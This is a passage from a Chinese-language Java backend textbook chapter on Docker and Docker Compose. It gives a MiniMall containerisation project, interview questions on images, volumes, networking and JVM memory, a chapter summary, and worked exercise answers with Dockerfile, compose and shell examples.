2. 先不用 Docker 验证应用： `mvn test` 通过；连接本机已有的中间件（或只连 MySQL）时， `java -jar` 能

启动，就绪端点返回 UP。

3. 按 51.10 节编写 Dockerfile， `docker build -t minimall:local .` ，用 `docker image history` 检查分

层。

4. 按 51.13 节编写 `compose.yaml` 与 `.env.example` ，用 `docker compose config` 检查变量替换结果，再 `docker compose up -d --build` 。
5. 按下面的命令演示持久化与重建，把每一步的输出记录下来：

**Shell**

` curl http://localhost:8080/api/products/15            `_# 访问_`  3  `_次_ ` curl http://localhost:8080/api/products/15/views      `_# 浏览量为_`  3 `

` docker compose down                                    `_# 删除容器和网络，保留数据卷_ ` docker compose up -d                                   `_# 全部容器重新创建_

` curl http://localhost:8080/api/products/15/views      `_# 仍然是_`  3 ` ` docker compose up -d --force-recreate app              `_# 只重建应用容器_

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

` docker compose down -v && docker compose up -d         `_# 删除数据卷后重新初始化_ ` curl http://localhost:8080/api/products/15/views      `_# 回到_`  0 `

参考实现见 配套源码/章节示例`/ch51-docker/` 。

**验收标准**

1. 在一台只安装了 Docker 的电脑上，执行 `cp .env.example .env` 和 `docker compose up -d --build` 后，

四个服务全部变为 `healthy` 。

2. `/actuator/health` 中 `db` 、 `redis` 、 `rabbit` 均为 `UP` ； `GET /api/products/15` 返回“机械键盘 K87 红 轴”；应用日志中出现浏览事件的消费记录。
3. `docker compose down` 再 `up -d` 后，浏览量与数据库数据都还在； `down -v` 之后数据回到初始状态。
4. 删除 `.env` 后执行 `docker compose up` ，Compose 给出缺少变量的明确提示，而不是带着空密码启动。
5. `docker compose exec app id` 显示应用不是以 root 运行； `docker inspect` 能看到内存上限为 1 GB。
6. README 能让一位没有参与开发的同学独立完成以上全部步骤。

笔者在没有 Docker 的电脑上完成了其中能在本机验证的部分： `mvn package` 时 4 个单元测试全部通过；应 用连接 MySQL 8.4.11（已导入同一份初始化 SQL）与 RabbitMQ 4.1.8 后， `GET /api/products/15` 返回 `{"id":15,"name":"`机械键盘`  K87  `红轴`","price":459.00,"stock":80,"status":"ON_SALE"}` ，日志中出现 `received product viewed event, productId=15` ； `compose.yaml` 用 js-yaml 解析并对照 Compose Specification 做了结构校验，在删掉 `.env` 中的变量后，校验脚本按 `${VAR:?}` 的规则报告了缺失的变量。

**扩展挑战**

1. 改用 `Dockerfile.layered` 构建，修改一行 Java 代码后再次构建，用 `docker image history` 观察哪一层 发生了变化、大小是多少。
2. 完成练习 51-11，为 Redis 加上密码，并让 RabbitMQ 的密码也只出现在 `.env` 中。
3. 增加一个只在需要时启动的服务：用 Compose 的 `profiles` 属性加入一个数据库管理工具，执行 `docker compose --profile tools up -d` 时才启动它。
4. 给每个服务配置日志轮转（51.15 节），并用 `docker compose up -d --wait` 改写 README 中的启动步

骤。

### 51.19 面试题

### 初级 Beginner

**Q1. 镜像和容器有什么区别？**

**参考答案：** 镜像是只读的模板，由多层文件系统和启动元数据组成；容器是镜像运行起来的实例，在镜像之 上加了一层可写层，本质是宿主机上一个被命名空间隔离、被 cgroup 限制的进程。一个镜像可以启动多个容 器，类似类和对象。删除容器只删除它的可写层，镜像不受影响；容器运行时产生的需要保留的数据，应该放 进数据卷。

**考察点：** 是否理解镜像的只读分层与容器的可写层，能否说出“容器的生命等于 1 号进程的生命”。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**Q2. Docker 容器和虚拟机有什么区别？** **参考答案：** 虚拟机通过 Hypervisor 虚拟出整台机器，每台都有自己的操作系统内核，隔离强，但体积以 GB 计、启动要几十秒以上。容器共享宿主机的内核，只打包应用和它需要的用户空间文件，用 namespace 隔 离、用 cgroup 限制资源，体积小、秒级启动，但隔离强度弱于虚拟机。两者常常组合使用：在云服务器（虚 拟机）里运行容器；Docker Desktop 也是先启动一个 Linux 虚拟机再在里面运行容器。 **考察点：** 能否从“是否有独立内核”这个根本区别出发，说清各自的代价与适用场景，而不是只背“容器更 轻量”。

**Q3. Dockerfile 有哪些常用指令？COPY 和 ADD 有什么区别？** **参考答案：** 常用的有 `FROM` 、 `WORKDIR` 、 `COPY` 、 `RUN` 、 `ENV` 、 `ARG` 、 `EXPOSE` 、 `USER` 、 `ENTRYPOINT` 、 `CMD` 、 `HEALTHCHECK` 。 `COPY` 只是从构建上下文或其他构建阶段复制文件； `ADD` 还会自动解压本地的 tar 包、支持从 URL 下载。 `ADD` 的行为比较隐式，一般优先用 `COPY` ，只有确实需要自动解压时才用 `ADD` 。另外， `ARG` 只在 构建时有效， `ENV` 会写进镜像、运行时也有效，两者都不能用来传递密码。

**考察点：** 是否真正写过 Dockerfile，是否知道 ARG 与 ENV 的作用范围和安全隐患。

**Q4. CMD 和 ENTRYPOINT 有什么区别？** **参考答案：** ENTRYPOINT 定义容器的主程序，CMD 提供默认参数（没有 ENTRYPOINT 时 CMD 就是默认 命令）。 ` docker run  `镜像 参数 中的参数会**替换** CMD，并**追加**到 ENTRYPOINT 之后；要替换 ENTRYPOINT 必须用 `--entrypoint` 。两者都应使用 exec 形式（JSON 数组）：shell 形式会以 `/bin/sh -c` 启动，1 号进程是 shell， `docker stop` 发出的 SIGTERM 到不了应用，无法优雅停机，最后被 SIGKILL，退 出码 137。Spring Boot 镜像的常见写法是 `ENTRYPOINT ["java", "-jar", "/app/app.jar"]` 。 **考察点：** 组合规则与 exec/shell 形式的信号问题，后者是区分“背过”和“踩过坑”的关键。

### 中级 Intermediate

**Q5. 数据卷有什么作用？命名卷和绑定挂载怎么选？** **参考答案：** 容器的可写层随容器删除，需要比容器活得更久的数据（数据库文件、消息队列数据、上传文 件）必须放在数据卷里。命名卷由 Docker 管理位置，跨平台一致，空卷首次挂载时会复制镜像中该目录的内 容，适合数据库等数据目录；绑定挂载把宿主机的指定目录挂进容器，适合配置文件、初始化脚本和开发时的 源码，但宿主机的权限会原样生效，在 Windows、macOS 上还有性能差异。配置类文件建议加 `:ro` 只读挂 载。数据卷不是备份，重要数据仍需定期备份。

**考察点：** 是否理解“容器是临时的、数据要外置”，以及两种挂载在权限、可移植性上的差异。

**Q6. 同一台机器上的容器之间如何通信？** **参考答案：** 把它们加入同一个**自定义网络**，Docker 内置的 DNS 会把容器名（Compose 中是服务名）解析 成容器当前的 IP，所以应用连接数据库写 `jdbc:mysql://mysql:3306/...` 。容器之间走的是 Docker 网络，不 需要端口映射，端口映射只用于宿主机或外部访问。默认的 bridge 网络不支持按名字解析；容器里的 `localhost` 指的是容器自己，不能用来访问其他容器。

**考察点：** 是否分得清“容器间通信”与“端口映射”，是否知道 localhost 在容器里的含义。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**Q7. 如何减小镜像体积？** **参考答案：** 一是多阶段构建，构建阶段用 JDK + Maven，运行阶段只用 JRE 并只复制 jar；二是选择合适的 基础镜像（JRE 而不是 JDK，必要时考虑更精简的发行版或 jlink 定制运行时）；三是用 `.dockerignore` 排除 `target/` 、 `.git` 等无关文件；四是把相关的 `RUN` 合成一条并在同一层里清理缓存（如 `rm -rf` `/var/lib/apt/lists/*` ），因为在后面的层里删除文件并不能减小前面层的体积；五是用 Spring Boot 分层 jar，虽然不减少总体积，但让每次发布需要传输的数据从几十 MB 降到几十 KB。

**考察点：** 是否理解分层的累加性（后层删除不减体积），能否结合 Java 应用给出具体手段。

**Q8. 镜像分层和构建缓存是怎么回事？Dockerfile 的指令顺序为什么重要？** **参考答案：** 每条修改文件系统的指令产生一层，层按内容摘要标识、可以在镜像之间共享。构建时，Docker 对每条指令检查缓存：父层相同、指令相同（ `COPY` / `ADD` 还要比较文件内容）就复用；某一步缓存失效后， 后面所有步骤都要重新执行。所以应当把变化少的放前面：先复制 `pom.xml` 下载依赖，再复制源码打包，这 样只改代码时依赖层命中缓存，不必重新下载。

**考察点：** 能否用“缓存失效会向后传播”解释“先复制 pom.xml”的写法。

### 实践 Practical

**Q9. 你们的 Spring Boot 应用是怎样做成镜像的？Dockerfile 里有哪些关键点？** **参考答案：** 用多阶段构建：第一阶段 `maven:3.9-eclipse-temurin-21` ，先复制 `pom.xml` 执行 `dependency:resolve dependency:resolve-plugins` 缓存依赖，再复制 `src` 执行 `package -DskipTests` （测 试在 CI 中单独跑）；第二阶段 `eclipse-temurin:21-jre` ，创建非 root 用户，只复制 jar， `USER` 切换用户， `JAVA_TOOL_OPTIONS` 中设置 `-XX:MaxRAMPercentage=75.0` 、 `-XX:+ExitOnOutOfMemoryError` 和 UTC 时区，用 exec 形式的 ENTRYPOINT 启动以支持优雅停机。配置和密码不进镜像，运行时通过环境变量注入，同一个 镜像跑所有环境。

**考察点：** 能否完整讲出依赖缓存、运行镜像最小化、非 root、JVM 内存、信号处理、配置外置这几个要点， 以及每一点的理由。

**Q10. 容器里的 Java 应用，堆内存应该怎么设置？** **参考答案：** JDK 10 起 JVM 能识别容器的 cgroup 内存限制，默认最大堆是限制的 25%，偏小。推荐用 - `XX:MaxRAMPercentage` （常取 60–75）按比例设置，同一个镜像可以适配不同规格的容器；不要让 `-Xmx` 接近 容器上限，因为元空间、线程栈、直接内存等非堆内存也计入配额，总量超限时进程会被内核 SIGKILL（退出 码 137， `OOMKilled` 为 true）。配合 `ExitOnOutOfMemoryError` 让堆溢出时快速退出，并监控堆与非堆的实 际使用。

**考察点：** 是否理解“容器内存 = 堆 + 非堆”，能否区分 JVM 堆溢出（OutOfMemoryError）与容器 OOM Kill。

**Q11. 在 Docker Compose 中，如何保证应用在数据库准备好之后才启动？** **参考答案：** 给数据库定义 `healthcheck` （MySQL 用 `mysqladmin ping -h 127.0.0.1` ，走 TCP，避免初始化 阶段的临时实例被误判），应用的 `depends_on` 使用长语法 `condition: service_healthy` 。短语法只保证容

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

器先启动，不保证服务可用。但这只解决启动顺序，运行期间数据库重启或网络抖动时，应用仍要靠连接池重 连、降级和健康检查来应对。

**考察点：** 是否知道“容器启动”与“服务就绪”的区别，是否理解健康检查的边界。

**Q12. 容器启动后马上退出，你怎么排查？** **参考答案：** 先 `docker ps -a` 看退出码：0 说明主进程正常结束，往往是没有长期运行的主进程或命令写错； 1 通常是应用启动失败；127 是命令找不到；137 看 `OOMKilled` 。然后 `docker logs` 看最后的输出，Spring Boot 一般会有 `APPLICATION FAILED TO START` 或 `Application run failed` 和异常链。再用 `docker inspect` 查看实际的 Entrypoint、Cmd、环境变量和挂载。需要进一步验证时，用 `docker run -it --rm --` ` entrypoint sh  `镜像 进入同一个镜像手工执行启动命令。

**考察点：** 是否有“退出码 → 日志 → 配置 → 复现”的系统化排查思路。

### 场景 Scenario

**Q13. 线上容器频繁重启，** `docker ps -a` **显示** `Exited (137)` **，可能是什么原因？怎样定位？** **参考答案：** 137 = 128 + 9，进程被 SIGKILL 杀死。先看 `docker inspect -f '{{.State.OOMKilled}}'` ：为 true 是超出容器内存上限被内核杀死，此时应用日志通常戛然而止；为 false 则可能是 `docker kill` 、 `docker stop` 等待超时（例如 shell 形式的 ENTRYPOINT 收不到 SIGTERM）或外部脚本。内存问题再用 `docker stats` 和 JVM 指标看堆与非堆的占用，检查是否有人用 `-Xmx` 把堆设得接近上限、是否存在内存泄 漏。修复后要关注 `RestartCount` ，不能让重启策略掩盖问题。

**考察点：** 退出码的 128+N 规律、OOMKilled 字段，以及区分容器 OOM 与 JVM OOM 的能力。

**Q14. 应用在 IDEA 里能连上数据库，打成镜像放进 Compose 就连不上，可能有哪些原因？** **参考答案：** 按异常类型分析： `Connection refused` 多半是 JDBC URL 写了 `localhost` ，或者没有注入 `DB_URL` 而使用了本地默认值，在容器里 localhost 是应用容器自己； `UnknownHostException` 是服务名写错或 两个容器不在同一个网络； `Access denied` 是密码不一致，常见于改了 `.env` 但数据库在首次初始化时已经 用旧密码创建了用户；启动阶段偶发失败则是没有等数据库就绪（缺少 `service_healthy` ）。用 `docker` `compose exec app env` 、 `getent hosts mysql` 、 `docker compose config` 逐一验证。

**考察点：** 能否把“容器网络、配置注入、初始化时机”三类问题区分开，并给出验证命令。

**Q15. 同一个镜像要部署到测试和生产环境，配置和密码怎么管理？** **参考答案：** 镜像里只放代码和与环境无关的默认配置，环境差异通过外部化配置注入：环境变量（Spring Boot 的占位符或 `SPRING_DATASOURCE_URL` 这类规范名）、挂载的配置文件、 `SPRING_PROFILES_ACTIVE` 。密码 不写进镜像、不写进 Git：本地用不提交的 `.env` ；服务器上用权限受控的环境文件或密钥管理服务； Kubernetes 中用 Secret。这样“测试通过的那一个镜像”可以原封不动地发布到生产，差别只在配置（第 52 章）。

**考察点：** 是否理解“一次构建，到处运行”与十二要素应用中“配置与代码分离”的思想，以及密钥管理的 基本做法。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**Q16. Docker Compose 能用于生产吗？什么时候需要 Kubernetes？** **参考答案：** 单机、规模不大的系统可以用 Compose 部署，配合重启策略、健康检查、资源限制和日志轮 转，很多小团队就是这样做的。但 Compose 只管一台机器：不能跨主机调度，主机宕机后服务就中断，不 会因为健康检查失败而重启容器，也没有内建的滚动发布。需要多机高可用、自动扩缩容、频繁的不停机发布 时，才值得引入 Kubernetes，并且优先考虑云厂商的托管服务。

**考察点：** 能否根据规模和需求做技术选型，而不是“上来就用 K8s”。

### 51.20 本章小结

- **Docker 解决的是环境问题**：把应用连同运行环境打包成镜像，在任何装了 Docker 的机器上以同样的方 式运行，告别“在我电脑上能跑”。
- **容器是被隔离的进程**：共享宿主机内核，用 namespace 隔离、用 cgroup 限制资源；容器的生命等于 1 号进程的生命。Docker 由客户端、守护进程（dockerd → containerd → runc）、镜像、容器和镜像仓 库组成。
- **镜像是分层的**：只读层叠加加上容器的可写层；标签是可移动的指针，摘要是不变的内容标识；依赖固定 的次版本标签，不用 `latest` 。
- **三件基础设施**：端口映射 宿主机:容器 让外部访问容器，中间件只绑定 `127.0.0.1` ；数据卷让数据比容 器活得更久，有状态服务一律显式挂载命名卷；自定义网络提供按名字解析的 DNS，容器之间用服务名通 信，容器里的 localhost 是它自己。
- **Dockerfile 的关键是顺序和形式**：缓存失效会向后传播，先复制 `pom.xml` 再复制源码；ENTRYPOINT 用 exec 形式； `.dockerignore` 让上下文又小又安全。
- **Spring Boot 镜像的标准写法**：多阶段构建（ `maven:3.9-eclipse-temurin-21` → `eclipse-temurin:21-` `jre` ）、非 root 用户、 `-XX:MaxRAMPercentage=75.0` 、 `ExitOnOutOfMemoryError` 、UTC 时区；进阶可以用 分层 jar 或 Buildpacks。
- **镜像发布**： `docker build -t` 、 `docker tag` 、 `docker push` ，推送到 Docker Hub、GHCR 或 ACR；版本 号不可覆盖。
- **Compose 用一个文件声明整套环境**：服务名即主机名； `depends_on` + `condition: service_healthy` + `healthcheck` 保证启动顺序； `.env` 只用于变量替换， `environment` 和 `env_file` 才会注入容器； `down` 保留数据卷， `down -v` 删除数据卷。
- **排查有固定顺序**：状态与退出码 → 日志 → inspect → 进容器验证 → stats 与 events。记住 0、1、3、 127、137、143 的含义。
- **Kubernetes 是多机编排**：Pod、Deployment、Service 分别对应“实例、期望状态、稳定入口”，就 绪与存活探针对应 Actuator 的健康组。

**知识连接** **本章知识在后续章节的应用**

- 第 52 章：把 MiniMall 部署到服务器，进程管理从 systemd 演进到 Docker，并讨论生产配置与密 钥管理。
- 第 53 章：在 GitHub Actions 中构建本章的镜像并推送到 GHCR。
- 第 54 章：健康组、探针与指标监控，用 Compose 启动 Prometheus 与 Grafana。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

- 第 58 章：服务注册与发现解决容器 IP 不固定的问题，扩展挑战中用 Compose 编排全部微服务。
- 第 65 章：为 LearnHub 编写采用同样依赖分层写法的 Dockerfile（并说明 CI 中为什么不用缓存挂 载）与包含 Nginx 的完整 compose.yaml。

### 51.21 掌握检查清单（Mastery Checklist）

我能画出 Docker 的架构图，并说清容器与虚拟机在内核层面的区别。

我能用 `docker run` 的 `-d` 、 `-p` 、 `-e` 、 `-v` 、 `--name` 、 `--network` 、 `--restart` 启动一个 MySQL 容

器，并解释每个参数。

我能用 `docker ps -a` 、 `logs -f` 、 `exec -it` 、 `inspect -f` 查看容器的状态、日志、配置和挂载。

我能解释为什么容器里的 localhost 不是宿主机，并写出让应用容器连接 MySQL 容器的正确配置。

我能区分命名卷与绑定挂载，并演示删除重建容器后 MySQL 数据仍然存在。

我能不看资料写出 Spring Boot 的多阶段 Dockerfile，并逐行说明依赖缓存、非 root、JVM 内存参数和 时区的作用。

我能写出 ENTRYPOINT 与 CMD 不同组合时实际执行的命令，并说明 shell 形式带来的信号问题。

我能写出合适的 `.dockerignore` ，并排查“COPY 找不到文件”的构建错误。

我能为镜像打上带仓库前缀的标签，推送到 Docker Hub 或 GHCR，并说出版本标签的命名规则。

我能编写包含 app、MySQL、Redis、RabbitMQ 的 `compose.yaml` ，用健康检查控制启动顺序，并解释 每一行。

我能说清 `.env` 、 `environment` 、 `env_file` 的区别，以及为什么改了 `.env` 中的密码后数据库仍是旧密 码。

我能根据退出码 0、1、137、143 和 `OOMKilled` 判断容器退出的原因，并给出下一步的排查命令。

我能说出 Pod、Deployment、Service 分别解决什么问题，并看懂一份简单的 Deployment 清单。

### 51.22 练习答案与解析

**练习 51-1 解答**　镜像是只读模板，容器是“镜像的只读层 + 自己的可写层 + 运行的进程”。多个容器共享 同一份镜像层，删除容器只是删掉它自己的可写层和元数据，镜像不受影响。反过来，容器（哪怕已经停止） 依赖镜像的只读层才能存在、才能再次 `start` ，如果镜像被删掉，这些容器就失去了根文件系统，所以 Docker 拒绝删除仍被容器引用的镜像，要先 `docker rm` 这些容器。

**练习 51-2 解答**　虚拟机要启动一整套操作系统（加载内核、初始化系统服务），镜像里也包含完整的系统； 容器没有自己的内核，“启动”只是在宿主机上创建一个带命名空间和 cgroup 限制的进程，镜像里只需要应 用和必要的用户空间文件，所以快而小。但“共享内核”的前提是内核类型一致：Linux 容器里的程序调用的 是 Linux 系统调用，必须运行在 Linux 内核上。Windows 的内核不是 Linux，所以 Docker Desktop 借助 WSL 2 运行一个轻量的 Linux 虚拟机，容器运行在这台虚拟机的内核上。

**练习 51-3 解答**　写 `localhost` ：在应用容器里解析为容器自己，3306 上没有服务，得到 `Connection`

`refused` 。写宿主机局域网 IP：只有在 MySQL 容器用 `-p` 把 3306 映射到宿主机所有网卡、并且防火墙放行 时才通，绕了一圈宿主机，IP 变化时还要改配置，也违背了“中间件端口只绑定 127.0.0.1”的原则。写

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

`mysql` ：正确，前提是两个容器在同一个**自定义网络**中（Compose 自动满足），并且 `mysql` 正是 MySQL 的服务名或容器名；这种方式不需要任何端口映射。

**练习 51-4 解答**　（1）MySQL 数据目录用**命名卷**：数据由 Docker 管理，跨平台一致，权限由 Docker 处 理，生命周期独立于容器。（2）初始化脚本用**只读绑定挂载**：脚本是工程的一部分、要纳入 Git，绑定挂载 能直接使用工程里的文件， `:ro` 防止容器修改它。（3）开发时的 Nginx 配置用**绑定挂载**：在宿主机上编辑 后，容器里立刻看到新内容（再执行 `nginx -s reload` ）；生产环境则更推荐把配置打进镜像或用编排平台的 配置对象管理。

**练习 51-5 解答**　短语法只等依赖的容器**被启动**； `condition: service_healthy` 等依赖的健康检查**通过**。 MySQL 初始化需要十几秒以上，只用短语法时应用会在 MySQL 就绪之前连接而失败。即使有了健康检查， 应用仍然要考虑依赖暂时不可用：健康检查只管启动顺序，运行期间数据库可能重启、网络可能中断，要靠连 接池重连、超时设置、非核心功能降级（例如本章 Redis 故障时浏览计数只记 WARN）和如实的健康端点来 应对。

**练习 51-6 解答**　（1） `COPY . .` 复制了整个目录， `ProductService.java` 改变后这一步缓存失效，后面的 依赖下载和打包都要重新执行，第二阶段的 `COPY --from` 也随之重新执行；依赖层完全没有起到缓存作用。 （2）其他问题：没有 `# syntax` 指令（不影响基本功能，只是不能自动使用最新的稳定语法）；没有 `.dockerignore` 时 `COPY . .` 还会把 `target/` 、 `.git` 、 `.env` 带进构建阶段；运行阶段以 root 运行，没有 `USER` ； `ENV DB_PASSWORD=minimall123` 把密码写进了镜像；ENTRYPOINT 是 shell 形式，收不到 SIGTERM；没有设置 `MaxRAMPercentage` 与时区。改法即 51.10 节的 Dockerfile。

**练习 51-7 解答**　三个问题： `-p 8080` 只写了容器端口，Docker 会把它映射到宿主机上一个**随机端口**，在宿 主机 8080 上访问不到，应写 `-p 8080:8080` ； `--rm` 和 `--restart always` 互相矛盾（一个要求退出即删 除，一个要求退出后重启），Docker 会直接报错拒绝执行；没有 `-d` ，容器在前台运行，终端被日志占住。 修正： `docker run -d --name app -p 8080:8080 --restart unless-stopped minimall:1.0.0` （还需要通过 - `e` 和 `--network` 提供中间件的地址）。

**练习 51-8 解答**　（a） `java -jar /app/app.jar --spring.profiles.active=prod` ：ENTRYPOINT 加上 CMD 提供的默认参数。（b） `java -jar /app/app.jar --server.port=9090` ：镜像名后的参数**整体替换**了 CMD，所以 `--spring.profiles.active=prod` 不再存在，profile 回到默认值；要两者兼得就把两个参数都写 上。（c） `java -version` ： `--entrypoint` 替换了 ENTRYPOINT，按官方文档的说明它还会清除镜像默认的 CMD，镜像名后面的 `-version` 成为新入口的参数。容器打印 Java 版本后退出，常用来快速检查镜像里的 JRE 版本。

**练习 51-9 解答**　`DB_PASSWORD` 是 `secret2` 。推理分两步：第一步是变量插值， `${DB_PASSWORD:-secret4}` 在解析 compose.yaml 时被替换，shell 中的环境变量优先于 `.env` ，所以替换结果是 `secret2` ；第二步是注 入容器， `environment` 的优先级高于 `env_file` ， `app.env` 中的 `secret3` 被覆盖。 `LOG_LEVEL` 在 shell 和 `.env` 中都没有设置，取默认值 `INFO` 。这个例子说明： `.env` 和 shell 变量作用于“compose.yaml 本 身”， `env_file` 作用于“容器”，两者是不同阶段的事情。

**练习 51-10 解答**　参考写法（假设 `pom.xml` 中 `<finalName>shop-info</finalName>` ，并已引入 Actuator、 开启 `management.endpoint.health.probes.enabled=true` ，否则 `/liveness` 端点返回 404）：

`Dockerfile` **Dockerfile** `# syntax=docker/dockerfile:1`

```
FROM maven:3.9-eclipse-temurin-21 AS buildWORKDIR /workspace
```

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

COPY pom.xml . RUN mvn -B -q dependency:resolve dependency:resolve-plugins

COPY src ./src RUN mvn -B -q package -DskipTests

FROM eclipse-temurin:21-jre WORKDIR /app

RUN groupadd --system app && useradd --system --gid app --no-create-home app COPY --from=build /workspace/target/shop-info.jar app.jar

USER app EXPOSE 8080

ENV TZ=UTC JAVA\_TOOL\_OPTIONS="-XX:MaxRAMPercentage=70.0 -XX:+ExitOnOutOfMemoryError" HEALTHCHECK --interval=15s --timeout=5s --start-period=60s --retries=3 \\

 CMD curl -fsS http://localhost:8080/actuator/health/liveness \|\| exit 1 ENTRYPOINT \["java", "-jar", "/app/app.jar"\]

HEALTHCHECK 写在镜像里，任何运行它的环境（ docker run 、Compose）都会自动执行；Compose 中的 healthcheck 可以覆盖它。按官方约定，健康检查的退出码只用 0 和 1（2 保留），所以用 \|\| exit 1 把 curl 的各种失败码统一成 1。存活检查调用 liveness 而不是包含数据库的 readiness：数据库故障时重启应用 无济于事。

### 练习 51-11 解答　需要修改三处：

**YAML**

 redis: image: redis:7.4

 environment: REDIS\_PASSWORD: ${REDIS\_PASSWORD:?请在 .env 中设置 REDIS\_PASSWORD}

 command: \["sh", "-c", "exec redis-server --appendonly yes --requirepass \\"$$REDIS\_PASSWORD\\""\] healthcheck:

 test: \["CMD-SHELL", "redis-cli -a \\"$$REDIS\_PASSWORD\\" --no-auth-warning ping \| grep -q PONG"\] app:

 environment: REDIS\_PASSWORD: ${REDIS\_PASSWORD:?请在 .env 中设置 REDIS\_PASSWORD}

application.yml 中增加 spring.data.redis.password: ${REDIS\_PASSWORD:} （冒号后为空表示本地默认无 密码，第 44 章）， .env 中增加 REDIS\_PASSWORD=... 。 $$ 告诉 Compose“这是一个普通的 $ ，不要替 换”，于是容器里的 sh 收到的是 $REDIS\_PASSWORD ，在运行时从容器自己的环境变量中取值；如果只写一 个 $ ，Compose 会在解析文件时就替换它。 exec 让 redis-server 替换掉 sh 成为 1 号进程，能正确收到 停止信号。要注意一个副作用：Redis 官方镜像的入口脚本只有在第一个参数是 redis-server 时，才会把 /data 的属主改为 redis 用户并降权运行，命令改成以 sh 开头后， redis-server 会以 root 运行；想保留 降权，可以把 exec redis-server 写成 exec docker-entrypoint.sh redis-server ，让入口脚本照常完成这 一步。健康检查用 grep -q PONG 判断回复内容，无论 redis-cli 对 NOAUTH 之类的错误回复返回什么退出 码，结果都可靠。

### 练习 51-12 解答　参考命令（bash，在工程根目录执行；容器名就是其他容器访问它时用的主机名）：

**Shell**

docker network create minimall-net docker run -d --name mysql --network minimall-net --restart unless-stopped \\

 -e MYSQL\_ROOT\_PASSWORD=root-local-only -e MYSQL\_DATABASE=minimall \\ -e MYSQL\_USER=minimall -e MYSQL\_PASSWORD=minimall123 \\

 -v minimall-mysql-data:/var/lib/mysql \\ -v "$(pwd)/docker/mysql/init:/docker-entrypoint-initdb.d:ro" mysql:8.4

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

docker run -d --name redis --network minimall-net --restart unless-stopped \\ -v minimall-redis-data:/data redis:7.4 redis-server --appendonly yes

docker run -d --name rabbitmq --hostname rabbitmq --network minimall-net \\ --restart unless-stopped -e RABBITMQ\_DEFAULT\_USER=minimall \\

 -e RABBITMQ\_DEFAULT\_PASS=minimall123 -v minimall-rabbitmq-data:/var/lib/rabbitmq \\ rabbitmq:4.1-management

_# 用 docker logs 确认 MySQL 出现 port: 3306 的 ready for connections（初始化用的临时实例_ _# 显示 port: 0）、RabbitMQ 启动完成后再继续_

docker build -t minimall:local . docker run -d --name app --network minimall-net --restart unless-stopped -p 8080:8080 \\ --memory 1g \\

 -e DB\_URL="jdbc:mysql://mysql:3306/minimall?serverTimezone=UTC&characterEncoding=utf8" \\ -e DB\_USERNAME=minimall -e DB\_PASSWORD=minimall123 -e REDIS\_HOST=redis \\

 -e RABBITMQ\_HOST=rabbitmq -e RABBITMQ\_USERNAME=minimall -e RABBITMQ\_PASSWORD=minimall123 \\ minimall:local

_# 彻底清理（会删除数据）_ docker rm -f app mysql redis rabbitmq

docker volume rm minimall-mysql-data minimall-redis-data minimall-rabbitmq-data docker network rm minimall-net

### 对比之下就能体会 Compose 的价值：网络、卷、启动顺序、健康等待、命名规则都由它自动处理，而这里 要靠人记住和手工等待。

**练习 51-13 解答**　**原因**： /docker-entrypoint-initdb.d 中的脚本只在数据目录为空、第一次初始化时执 行。 mysql-data 卷一周前就初始化过了，入口脚本检测到已有数据库，跳过了全部初始化步骤，所以日志里 没有 running ... 这一行，新加的表自然不存在。**修复**：如果数据可以丢弃（纯本地环境）， docker compose down -v 后再 up -d ，脚本会重新执行；如果要保留数据，把新表的 DDL 放进单独的 02- coupons.sql （新环境初始化时自动执行），对已有环境手工执行一次： docker compose exec -T mysql mysql -uminimall -p\<密码\> minimall \< docker/mysql/init/02-coupons.sql （ -T 关闭伪终端，才能用 \< 把 文件传进去）。长期的做法是用 Flyway 管理数据库版本（第 52 章），让每个环境在应用启动时自动执行尚 未执行过的迁移脚本。

**练习 51-14 解答**　**根本原因**： RABBITMQ\_DEFAULT\_USER / RABBITMQ\_DEFAULT\_PASS 只在 RabbitMQ 的数据库 为空、第一次启动时用来创建用户。 rabbitmq-data 卷里已经有 minimall 用户和旧密码，修改 .env 不会改 变它；而 app 拿到的是新密码，登录被拒绝（ ACCESS\_REFUSED ）。笔者实测发现，Spring AMQP 把**认证失** **败**视为致命错误，监听容器启动失败导致整个应用上下文启动失败，JVM 以退出码 1 结束，重启策略又不断 把它拉起，于是出现 Restarting (1) 。（相比之下，RabbitMQ 只是暂时连不上时，应用仍能正常启动，监 听容器会在后台不断重试，本章工程中发送消息失败只记 WARN。）**修复一**（保留数据）：在 Broker 中修 改密码，再重启应用：

**Shell**

docker compose exec rabbitmq rabbitmqctl change\_password minimall '新密码' docker compose restart app

### 修复二（数据可以丢弃）： docker compose down -v 后重新 up -d ，用新密码重新初始化。MySQL 也有完

### 全相同的问题，保留数据时要执行 ALTER USER 'minimall'@'%' IDENTIFIED BY '新密码'; 。

### 练习 51-15 解答　shell 形式的 ENTRYPOINT 实际执行 /bin/sh -c "java -jar /app/app.jar" ，1 号进程

### 是 sh ，它不把 SIGTERM 转发给 Java 子进程。 docker compose stop 发出 SIGTERM 后，Java 什么都没收 到，Docker 等待 10 秒（他的 compose.yaml 没有设置 stop\_grace\_period ，用的是默认值）后发送 SIGKILL，于是退出码是 137，Spring Boot 的优雅停机根本没有执行，日志中也就没有 Commencing

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

`graceful shutdown` 。修复：改成 exec 形式 `ENTRYPOINT ["java", "-jar", "/app/app.jar"]` 。修复后 `stop` 几乎立刻返回，退出码变成 143，日志中出现优雅停机的两行输出。

**练习 51-16 解答**　Compose 在**解析文件时**就会替换所有的 `$VAR` 和 `${VAR}` ，取值来源是执行命令的 shell 和 `.env` ，而不是容器里的环境变量。 `MYSQL_ROOT_PASSWORD` 只写在 mysql 服务的 `environment` 中，shell 和 `.env` 里都没有，于是被替换成空字符串并打印警告，健康检查实际执行的是 `-p` （后面没有密码）。改法是 写成 `$$` ，让容器里的 shell 在运行时展开，并加上引号以防密码中有特殊字符：

**YAML**

```
healthcheck:
  test: ["CMD-SHELL", "mysqladmin ping -h 127.0.0.1 -uroot -p\"$$MYSQL_ROOT_PASSWORD\" --silent"]
```

